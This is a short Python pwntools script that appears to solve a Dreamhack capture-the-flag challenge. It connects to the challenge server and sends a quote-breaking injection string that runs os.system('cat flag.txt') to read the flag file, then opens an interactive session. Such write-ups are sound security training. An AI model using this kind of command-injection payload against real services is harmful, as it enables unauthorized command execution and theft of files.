from pwn import *

HOST, PORT = 'host3.dreamhack.games', 19105
r = remote(HOST, PORT)
# r = process(['python3', 'chall.py'])

input = "\";import os; os.system('cat flag.txt');\""
r.sendlineafter(b'>>> ', input.encode())

r.interactive()